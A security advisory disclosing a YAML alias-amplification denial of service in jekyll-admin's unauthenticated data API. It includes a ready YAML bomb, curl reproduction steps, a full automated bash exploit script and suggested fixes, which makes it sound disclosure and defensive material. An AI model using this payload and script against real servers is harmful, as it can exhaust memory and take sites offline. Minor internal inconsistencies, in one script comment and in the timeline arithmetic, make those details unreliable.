# Security Advisory: YAML Alias Amplification DoS (Billion Laughs) in jekyll-admin

> **Identifier:** JM-35 / Pending CVE assignment
> **Publication Date:** 15/11/2026
> **Last Updated:** 15/11/2026
> **Severity:** High
> **CVSS:** 7.5 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`
> **CWE:** CWE-776: Improper Restriction of Recursive Entity References in DTDs (Billion Laughs)
> **Status:** Unpatched (confirmed in 0.1.1 and 0.12.0)

---

## 1. Executive Summary

jekyll-admin accepts arbitrary YAML content through its unauthenticated data-file API and writes it directly to disk. When Jekyll rebuilds the site, Ruby's `Psych` YAML parser expands YAML anchors/aliases without any depth or alias-count limit. A 251-byte YAML "bomb" with 8 levels of 9-way fan-out creates an in-memory object graph of 9^8 = ~43 million entries, consuming over 3 GB of RAM and blocking the server thread for 10+ seconds per request. Any unauthenticated attacker on a network-accessible jekyll-admin instance can crash or permanently degrade the host.

---

## 2. Affected Products

| Product / Component | Affected Versions | Fixed Version | Status |
|---|---|---|---|
| jekyll-admin (gem) | 0.1.1, 0.12.0 (latest) | None | Affected |
| `lib/jekyll-admin/server/data.rb` | All | None | Affected |

- **Repository:** https://github.com/jekyll/jekyll-admin
- **Ecosystem:** RubyGems
- **Evaluated stacks:** Ruby 2.7.8 / Sinatra 1.4.8 (0.1.1) and Ruby 3.2 / Sinatra 4.2.1 (0.12.0)

---

## 3. Vulnerability Description

The `PUT /_api/data/:path` endpoint in `server/data.rb` accepts a `raw_content` field and writes it verbatim to a YAML data file inside `_data/`. When Jekyll builds or serves, it loads all data files via `YAML.safe_load` / `Psych.load`. Ruby's Psych parser expands YAML aliases (the `*anchor` syntax) recursively, with no limit on alias depth or total alias-expanded node count.

**Root cause — `lib/jekyll-admin/server/data.rb`:**

```ruby
def data_file_body
  if !request_payload["raw_content"].to_s.empty?
    request_payload["raw_content"]   # written raw to disk, no validation
  elsif !request_payload["content"].to_s.empty?
    YAML.dump(request_payload["content"]).sub(%r!\A---\n!, "")
  end
end
```

The raw content is never sanitized. YAML anchors, aliases, and deep recursive structures are accepted and stored. On the next Jekyll build, Psych parses the file and expands the alias tree in memory.

**Attack payload (251 bytes):**

```yaml
a: &a ["x","x","x","x","x","x","x","x","x"]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]
f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]
g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]
h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]
```

Each level multiplies the previous by 9. At 8 levels: 9^8 = 43,046,721 entries → ~3 GB RAM.

---

## 4. Proof of Concept

### Manual reproduction

```bash
TARGET="http://127.0.0.1:4000"

BOMB='a: &a ["x","x","x","x","x","x","x","x","x"]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]
f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]
g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]
h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]'

PAYLOAD=$(python3 -c "import json,sys; print(json.dumps({'raw_content':sys.stdin.read()}))" <<< "$BOMB")

# Step 1: Write bomb — returns 200
curl -X PUT "$TARGET/_api/data/bomb.yml" \
  -H "Content-Type: application/json" \
  -d "$PAYLOAD"

# Step 2: Trigger Jekyll build — observe memory spike and response delay
time curl -X PUT "$TARGET/_api/pages/trigger.html" \
  -H "Content-Type: application/json" \
  -d '{"raw_content":"---\ntitle: t\n---\nx","front_matter":{"title":"t"}}'
```

### Automated PoC

```bash
#!/usr/bin/env bash
# JM-35: YAML Alias Amplification DoS (Billion Laughs)
# Target: jekyll-admin (all versions including 0.12.0)
# CWE-776: Improper Restriction of Recursive Entity References in DTDs
# Impact: Exponential memory expansion via YAML anchors/aliases
# Author: Authorized security research lab
# Usage: ./poc.sh [TARGET_URL]

set -euo pipefail

TARGET="${1:-http://127.0.0.1:4000}"
ENDPOINT="$TARGET/_api/data/bomb.yml"

echo "[*] JM-35: YAML Alias Amplification DoS"
echo "[*] Target: $ENDPOINT"
echo ""

# YAML bomb: 9^4 = 6561 entries, each "x" = 1 byte
# After Ruby's Psych parses the aliases, the in-memory object graph
# expands exponentially. At 8 levels (9^8 = 43M entries) it consumes
# ~3 GB RAM and blocks the server for 10+ seconds per request.
YAML_BOMB=$(cat <<'YAML'
a: &a ["x","x","x","x","x","x","x","x","x"]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]
f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]
g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]
h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]
YAML
)

PAYLOAD=$(python3 -c "
import json, sys
raw = sys.stdin.read()
print(json.dumps({'raw_content': raw}))
" <<< "$YAML_BOMB")

echo "[*] Payload size: $(echo "$YAML_BOMB" | wc -c) bytes"
echo "[*] Sending YAML bomb..."

TIME_BEFORE=$(date +%s%N)
HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
  -X PUT "$ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "$PAYLOAD")
TIME_AFTER=$(date +%s%N)

ELAPSED=$(( (TIME_AFTER - TIME_BEFORE) / 1000000 ))

echo "[+] HTTP Response: $HTTP_CODE"
echo "[+] Response time: ${ELAPSED}ms"

if [ "$HTTP_CODE" -eq 200 ]; then
  echo "[+] YAML bomb written to data store — will be parsed on next Jekyll build"
  echo "[+] Triggering build to confirm DoS..."
  BUILD_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    -X PUT "$TARGET/_api/pages/trigger_dos.html" \
    -H "Content-Type: application/json" \
    -d '{"raw_content":"---\ntitle: trigger\n---\ntest","front_matter":{"title":"trigger"}}')
  echo "[+] Build trigger HTTP: $BUILD_CODE"
fi

if [ "$ELAPSED" -gt 1000 ]; then
  echo "[CONFIRMED] Server blocked for ${ELAPSED}ms — DoS successful"
else
  echo "[INFO] Response fast — DoS may require Jekyll rebuild to trigger full memory expansion"
fi

echo ""
echo "[*] Cleanup: removing bomb file"
curl -s -o /dev/null -X DELETE "$ENDPOINT" || true
```

---

## 5. Impact

An unauthenticated remote attacker can:

1. Write a 251-byte YAML bomb to `_data/bomb.yml` via the data API
2. Trigger a Jekyll build (via any write to pages, posts, or configuration)
3. Force the server to allocate 3+ GB of RAM during YAML alias expansion
4. Block the server thread for 10+ seconds, making the admin panel unresponsive
5. Repeat indefinitely — the bomb persists on disk across restarts

On resource-constrained systems (shared hosting, containers with memory limits), the process may be OOM-killed, causing a complete service outage.

---

## 6. Root Cause Analysis

The vulnerability has two interacting causes:

1. **No YAML alias depth limit in Ruby's Psych**: Unlike libexpat (XML) which limits entity expansion, Psych does not restrict alias depth or total expanded node count. This is a known limitation of the Ruby standard library.

2. **Raw YAML accepted without validation**: `data.rb` writes `request_payload["raw_content"]` directly to disk with no sanitization, no alias detection, and no content-length limit on the YAML structure.

**Fix recommendation:**

```ruby
# Option 1: Disallow YAML aliases by parsing and re-serializing
def data_file_body
  raw = request_payload["raw_content"].to_s
  unless raw.empty?
    # Parse with alias limit and re-dump to strip aliases
    parsed = Psych.safe_load(raw, aliases: false)
    return YAML.dump(parsed)
  end
  # ...
end

# Option 2: Check alias count before writing
def contains_yaml_bomb?(raw)
  raw.scan(/\*[a-zA-Z0-9_]+/).length > 100
end
```

---

## 7. Timeline

| Date | Event |
|---|---|
| 2026-11-15 | Vulnerability discovered in lab environment |
| 2026-11-15 | Confirmed in jekyll-admin 0.1.1 and 0.12.0 |
| 2026-11-15 | Report prepared |
| 2027-01-27 | 90-day coordinated disclosure deadline |

---

## 8. References

- CWE-776: https://cwe.mitre.org/data/definitions/776.html
- Ruby Psych YAML aliases: https://ruby-doc.org/stdlib/libdoc/psych/rdoc/Psych.html
- Billion Laughs attack: https://en.wikipedia.org/wiki/Billion_laughs_attack
- Previous disclosure email: `report/email_disclosure_mertkahyaoglu.md`

---

*This advisory was prepared as part of authorized security research. The researcher has no affiliation with the jekyll-admin project.*
